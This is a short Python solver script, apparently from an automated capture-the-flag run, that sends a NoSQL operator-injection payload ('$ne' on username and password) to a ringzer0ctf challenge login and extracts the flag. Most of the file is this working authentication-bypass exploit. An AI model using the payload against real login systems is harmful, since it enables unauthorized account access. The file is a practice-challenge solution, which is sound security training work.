#!/usr/bin/env python3
import os
import re
from urllib.request import Request, urlopen

BASE = "http://challenges.ringzer0ctf.com:10308/"
PAYLOAD = b"username%5B%24ne%5D=&password%5B%24ne%5D="


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE_SUPPLIED")
    req = Request(
        BASE,
        data=PAYLOAD,
        headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": "codex-ctf-solve/1.0",
        },
    )
    with urlopen(req, timeout=15) as resp:
        body = resp.read().decode("utf-8", errors="replace")
    flags = re.findall(r"FLAG-[A-Za-z0-9_{}@!#%:;.,+=/\\-]+", body)
    if not flags:
        print(f"VERIFY_NONCE={nonce}")
        print("NO_FLAG")
        raise SystemExit(1)
    print(f"VERIFY_NONCE={nonce}")
    print(flags[0])


if __name__ == "__main__":
    main()
